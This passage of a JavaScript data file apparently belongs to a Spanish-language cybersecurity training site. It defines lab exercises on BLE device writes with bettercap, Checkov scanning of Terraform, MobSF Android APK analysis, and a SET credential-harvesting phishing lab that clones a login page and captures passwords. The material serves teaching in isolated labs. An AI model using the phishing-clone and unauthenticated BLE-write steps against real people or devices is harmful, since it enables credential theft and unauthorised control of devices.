      { title: 'Leer y escribir características', desc: 'Solo en dispositivos propios y con consentimiento.', code: 'ble.write AA:BB:CC:DD:EE:FF ff01 68656c6c6f' },
    ],
    checks: [
      'hciconfig  →  hci0: UP RUNNING',
      'ble.show  →  lista de dispositivos con RSSI',
      'ble.enum  →  características con flags READ / WRITE / NOTIFY',
      'ble.write sobre una característica WRITE  →  respuesta del dispositivo',
    ],
    usecases: ['Auditoría de dispositivos IoT domésticos propios', 'Investigación de privacidad en wearables', 'Preparación de CTFs de hardware'],
    term: [
      { cls: 'dim', text: '[*] bettercap — ble.recon activo' },
      { cls: 'ok', text: '[+] 7 dispositivos BLE en rango' },
      { cls: 'warn', text: '[!] "SmartLock-A3F2"  -48dBm' },
      { cls: 'warn', text: '[!] GATT char 0xff01  →  WRITE sin autenticación' },
      { cls: 'ok', text: '[+] ble.write 0xff01  →  NOTIFY: 0x01 (OK)' },
    ],
    resources: [
      { name: 'Bettercap BLE', url: 'https://www.bettercap.org/modules/ble/' },
      { name: 'Bluetooth Assigned Numbers', url: 'https://www.bluetooth.com/specifications/assigned-numbers/' },
    ],
  },

  // ── CLOUD ─────────────────────────────────────────────
  {
    id: 28, title: 'Escaneo de Terraform con Checkov', level: 'intermediate', cat: 'cloud',
    tags: ['cloud', 'IaC', 'Terraform', 'DevSecOps'], xp: 115,
    desc: 'Analiza código Terraform, CloudFormation y Kubernetes en busca de misconfiguraciones de seguridad antes del despliegue: buckets públicos, cifrado desactivado, puertos abiertos.',
    problem: 'La infraestructura como código replica un error en cientos de recursos. Detectarlo en el pull request es mucho más barato que en producción.',
    tools: ['Checkov', 'tfsec', 'Terraform', 'pre-commit'],
    install: `pip install checkov
checkov --version`,
    steps: [
      { title: 'Instalar Checkov', desc: 'Paquete Python, también disponible como imagen Docker.', code: 'pip install checkov\ncheckov --version' },
      { title: 'Escanear un directorio', desc: 'Analiza todos los .tf del árbol.', code: 'checkov -d ./infra --compact' },
      { title: 'Filtrar y justificar excepciones', desc: 'Salta un check con motivo documentado.', code: '# en el recurso .tf:\n# checkov:skip=CKV_AWS_18:logging gestionado a nivel de cuenta\ncheckov -d ./infra --check CKV_AWS_20,CKV_AWS_21' },
      { title: 'Integrar en pre-commit y CI', desc: 'Bloquea el merge si hay fallos.', code: '# .pre-commit-config.yaml → repo: https://github.com/bridgecrewio/checkov\n# GitHub Actions:\n- uses: bridgecrewio/checkov-action@master\n  with: { directory: infra/, output_format: sarif }' },
    ],
    checks: [
      'checkov --version  →  3.x',
      'checkov -d .  →  tabla con PASSED / FAILED / SKIPPED',
      'checkov -d . -o json  →  salida procesable',
      'exit code 1 cuando existen checks FAILED',
    ],
    usecases: ['Gate de seguridad en pull requests de infraestructura', 'Cumplimiento CIS / PCI en despliegues cloud', 'Inventario de deuda de seguridad en IaC existente'],
    term: [
      { cls: 'dim', text: '[*] checkov 3.2.x — escaneando ./infra' },
      { cls: 'warn', text: '[!] FAILED CKV_AWS_18  aws_s3_bucket.data — sin access logging' },
      { cls: 'warn', text: '[!] FAILED CKV_AWS_20  aws_s3_bucket.data — permite lectura pública' },
      { cls: 'ok', text: '[+] Passed: 47   Failed: 6   Skipped: 2' },
      { cls: 'ok', text: '[+] Reporte: results.sarif' },
    ],
    resources: [
      { name: 'Checkov Docs', url: 'https://www.checkov.io' },
      { name: 'tfsec', url: 'https://github.com/aquasecurity/tfsec' },
    ],
  },

  // ── REVERSE ENGINEERING ───────────────────────────────
  {
    id: 29, title: 'Análisis de APK Android con MobSF', level: 'intermediate', cat: 're',
    tags: ['RE', 'Android', 'APK', 'mobile'], xp: 130,
    desc: 'Analiza aplicaciones Android de forma estática y dinámica: permisos peligrosos, secrets hardcodeados, tráfico en claro y uso de criptografía débil.',
    problem: 'Las apps móviles empaquetan claves de API, endpoints internos y lógica sensible que se extrae en minutos con las herramientas adecuadas.',
    tools: ['MobSF', 'jadx', 'apktool', 'Frida'],
    install: `docker pull opensecurity/mobile-security-framework-mobsf:latest
docker run -it --rm -p 8000:8000 opensecurity/mobile-security-framework-mobsf:latest`,
    steps: [
      { title: 'Levantar MobSF', desc: 'Contenedor con toda la cadena de análisis lista.', code: 'docker run -it --rm -p 8000:8000 opensecurity/mobile-security-framework-mobsf:latest\n# http://localhost:8000' },
      { title: 'Subir el APK', desc: 'Arrastra el .apk; genera el informe estático.', code: '# Interfaz web → Upload & Analyze\n# o vía API:\ncurl -F "file=@app-release.apk" http://localhost:8000/api/v1/upload -H "Authorization: <API_KEY>"' },
      { title: 'Revisar hallazgos', desc: 'Permisos, certificado de firma, secrets, dominios, CVSS.', code: '# Secciones clave del informe:\n# - Permissions (dangerous)\n# - Hardcoded secrets / Firebase / API keys\n# - Network Security (cleartext traffic)' },
      { title: 'Análisis manual con jadx', desc: 'Descompila a Java para revisar la lógica.', code: 'jadx -d salida app-release.apk\ngrep -rE "http://|api_key|BEGIN RSA|password" salida/sources | head' },
    ],
    checks: [
      'MobSF accesible en :8000',
      'informe estático generado con "Security Score"',
      'jadx descompila el APK sin errores fatales',
      'secrets y URLs listados en el informe',
    ],
    usecases: ['Auditoría de apps propias antes de publicarlas', 'Bug bounty en programas de móvil', 'Análisis de adware y stalkerware'],
    term: [
      { cls: 'dim', text: '[*] MobSF 4.x — analizando app-release.apk' },
      { cls: 'warn', text: '[!] Permiso peligroso: READ_SMS, RECORD_AUDIO' },
      { cls: 'warn', text: '[!] Secret: "AIzaSy..." (Google API key) en strings.xml' },
      { cls: 'warn', text: '[!] android:usesCleartextTraffic = true' },
      { cls: 'ok', text: '[+] Security Score: 42/100  →  informe PDF' },
    ],
    resources: [
      { name: 'MobSF Docs', url: 'https://mobsf.github.io/docs/' },
      { name: 'OWASP MASTG', url: 'https://mas.owasp.org' },
    ],
  },

  // ── SOCIAL ENGINEERING ────────────────────────────────
  {
    id: 30, title: 'Credential harvesting con SET (lab)', level: 'beginner', cat: 'social',
    tags: ['social eng.', 'phishing', 'SET', 'concienciación'], xp: 80,
    desc: 'Usa el Social-Engineer Toolkit para clonar una página de login y capturar credenciales en un laboratorio aislado, entendiendo el flujo completo de un ataque de phishing.',
    problem: 'Explicar el phishing con diapositivas no convence. Ver lo fácil que es clonar un login y capturar una contraseña en tu propia red cambia la percepción del riesgo.',
    tools: ['SET (setoolkit)', 'Apache', 'GoPhish', 'DNS local'],
    install: `sudo apt install set apache2 -y
sudo setoolkit`,
    steps: [
      { title: 'Lanzar SET', desc: 'Acepta los términos de uso ético al arrancar.', code: 'sudo setoolkit\n# 1) Social-Engineering Attacks' },
      { title: 'Elegir Credential Harvester', desc: 'Ruta de menús hasta el clonador de sitios.', code: '# 2) Website Attack Vectors\n# 3) Credential Harvester Attack Method\n# 2) Site Cloner' },
      { title: 'Configurar el clon', desc: 'IP local para recibir el POST y una web de test propia.', code: '# POST back IP: 192.168.56.10 (tu host en la red de lab)\n# URL a clonar: http://lab.local/login  (página propia)' },
      { title: 'Capturar y revisar', desc: 'Las credenciales quedan en texto y en el reporte.', code: 'sudo tail -f /var/www/html/harvester_*.txt\n# o en la propia consola de SET' },
    ],
    checks: [
      'setoolkit  →  abre el menú principal',
      'el clon responde en http://TU_IP_LAB',
      'un login de prueba redirige al sitio real',
      'harvester_*.txt contiene usuario y contraseña de prueba',
    ],
    usecases: ['Formación de concienciación interna con autorización', 'Demostración de riesgo para dirección', 'Complemento práctico a campañas con GoPhish'],
    term: [
      { cls: 'dim', text: '[*] SET 8.x — Credential Harvester / Site Cloner' },
      { cls: 'ok', text: '[+] Clonando http://lab.local/login ...' },
      { cls: 'ok', text: '[+] Servidor HTTP en 192.168.56.10:80' },
      { cls: 'warn', text: '[!] POST recibido de 192.168.56.37' },
      { cls: 'ok', text: '[+] usuario=jdoe  passwd=Verano2025!  capturado' },
    ],
    resources: [
      { name: 'SET GitHub', url: 'https://github.com/trustedsec/social-engineer-toolkit' },
      { name: 'SANS OUCH! Newsletter', url: 'https://www.sans.org/newsletters/ouch/' },
    ],
  },
]

export const CATEGORIES = [
  { id: 'redes', label: 'Redes', icon: 'Network', dot: 'bg-blue-400' },
  { id: 'malware', label: 'Malware', icon: 'Bug', dot: 'bg-red-400' },
  { id: 'cripto', label: 'Cripto', icon: 'Lock', dot: 'bg-amber-400' },
  { id: 'web', label: 'Web / OWASP', icon: 'Globe', dot: 'bg-purple-400' },
  { id: 'forense', label: 'Forense', icon: 'Search', dot: 'bg-teal-400' },
  { id: 'wifi', label: 'WiFi / Wireless', icon: 'Wifi', dot: 'bg-cyan-400' },
  { id: 'iot', label: 'IoT / Hardware', icon: 'Cpu', dot: 'bg-orange-400' },
  { id: 'cloud', label: 'Cloud / DevSecOps', icon: 'Cloud', dot: 'bg-sky-400' },
  { id: 're', label: 'Reverse Eng.', icon: 'Binary', dot: 'bg-pink-400' },
  { id: 'social', label: 'Social Eng.', icon: 'Users', dot: 'bg-lime-400' },
]
